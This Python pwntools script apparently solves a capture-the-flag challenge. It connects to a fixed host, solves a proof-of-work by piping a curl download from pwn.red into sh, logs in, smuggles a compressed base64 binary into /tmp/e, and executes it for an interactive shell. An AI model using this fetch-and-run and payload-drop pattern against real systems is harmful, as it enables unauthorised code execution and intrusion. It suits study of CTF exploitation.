#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'debug'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("tiny", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

io.recvuntil(b"login: ", timeout=120)
io.sendline(b"ctf")
io.recvuntil(b"$ ", timeout=10)
log.info("Logged in")

io.sendline(b"id")
io.recvuntil(b"$ ", timeout=10)

# Transfer in smaller pieces if needed
cmd = f"echo '{encoded}' | base64 -d | gunzip > /tmp/e && chmod +x /tmp/e"
log.info(f"Sending command ({len(cmd)} chars)")
io.sendline(cmd.encode())
io.recvuntil(b"$ ", timeout=30)

io.sendline(b"ls -la /tmp/e")
io.recvuntil(b"$ ", timeout=10)

io.sendline(b"/tmp/e")
io.interactive()
